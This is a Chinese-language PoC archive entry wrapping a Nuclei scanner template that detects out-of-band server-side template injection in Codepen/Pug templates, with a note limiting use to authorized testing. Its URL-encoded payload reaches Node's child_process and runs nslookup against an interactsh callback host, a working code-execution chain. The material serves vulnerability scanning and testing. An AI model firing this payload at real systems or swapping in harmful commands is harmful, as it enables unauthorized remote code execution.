---
title: 'codepen-oob: Codepen - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Codepen
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/codepen-oob.yaml
biupoc_url: https://poc.biu.life/ti/gMCIHGN1eqhOVxeHVXVl-Wcj1T0apgUo9Nh9bvPcN6gQyr1vQsi0Z_pWAEoLbPJYajAdh3M-07xbEn8FI20Biq5Fc7i7ha5n
references:
- https://pentest-tools.com/vulnerabilities-exploits/codepen-out-of-band-template-injection_26562
- https://s4e.io/tools/codepen-out-of-band-template-injection-ssti-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://blackhat.com/docs/us-15/materials/us-15-Kettle-Server-Side-Template-Injection-RCE-For-The-Modern-Web-App-wp.pdf
---

# codepen-oob: Codepen - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gMCIHGN1eqhOVxeHVXVl-Wcj1T0apgUo9Nh9bvPcN6gQyr1vQsi0Z_pWAEoLbPJYajAdh3M-07xbEn8FI20Biq5Fc7i7ha5n) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Codepen
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: codepen-oob

info:
  name: Codepen - Out of Band Template Injection
  author: ritikchaddha
  severity: high
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md#codepen
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "-%20var%20x%3Droot.process%20-%20x%3Dx.mainModule.require%20-%20x%3Dx(%27child_process%27)%20%3D%20x.exec(%27nslookup%20-type%3DSRV%20{{interactsh-url}}%27)"

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4b0a00483046022100e27481698d8336750623b7e91390c3541b578fdb99427935d92321df6e9fd034022100c44a2d500e417f78f771fa416450b2d0913c24d23ac7ad010ca4288fed3ca20b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_codepen-oob-codepen-out-of-band-template-injection.yaml`](../../pocs/2025/2025_codepen-oob-codepen-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/codepen-oob.yaml
- https://pentest-tools.com/vulnerabilities-exploits/codepen-out-of-band-template-injection_26562
- https://s4e.io/tools/codepen-out-of-band-template-injection-ssti-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://blackhat.com/docs/us-15/materials/us-15-Kettle-Server-Side-Template-Injection-RCE-For-The-Modern-Web-App-wp.pdf
